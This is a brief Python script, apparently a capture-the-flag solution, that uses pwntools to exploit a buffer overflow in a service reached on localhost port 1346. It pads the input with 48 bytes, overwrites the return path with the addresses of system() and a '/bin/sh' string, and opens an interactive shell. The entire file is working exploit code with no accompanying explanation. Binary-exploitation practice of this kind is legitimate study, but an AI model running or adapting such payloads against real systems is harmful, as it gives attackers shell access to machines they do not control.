from pwn import *

payload = b"A" * 48            # 48 bytes of padding
payload += p32(0x080492a0)     # location of system() call
payload += p32(0x0804a0a9)     # location of "/bin/sh" string

p = remote("localhost", 1346)  # This will be different in the real challenge

print(p.recvuntil(b"> "))
p.sendline(b"2")
print(p.recvuntil(b":\n"))
p.sendline(payload)
p.interactive()
